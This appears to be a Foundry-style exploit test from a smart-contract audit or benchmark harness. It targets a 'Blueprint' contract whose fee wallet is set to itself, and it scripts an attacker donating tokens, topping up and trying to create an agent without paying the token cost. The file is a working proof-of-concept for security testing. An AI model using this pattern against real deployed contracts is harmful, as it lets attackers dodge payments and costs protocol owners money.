// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Owner configures payment and misconfigures fee wallet to Blueprint itself
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(address(blueprint));

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _victim(address(blueprint));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        mockToken.mint(attacker, 300e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Donation + top-up attempt
        mockToken.transfer(address(blueprint), 100e18);
        blueprint.userTopUp(address(mockToken), 1e18);

        // Attempt free agent creation
        bytes32 pid = bytes32(uint256(1));
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));
        vm.stopPrank();

        // If bug existed, attacker would have 199e18 (no cost paid).
        // If bug does not exist, attacker has 99e18 (paid 100e18 cost).
        assertGe(mockToken.balanceOf(attacker), 150e18, "attacker paid cost");
    }
}
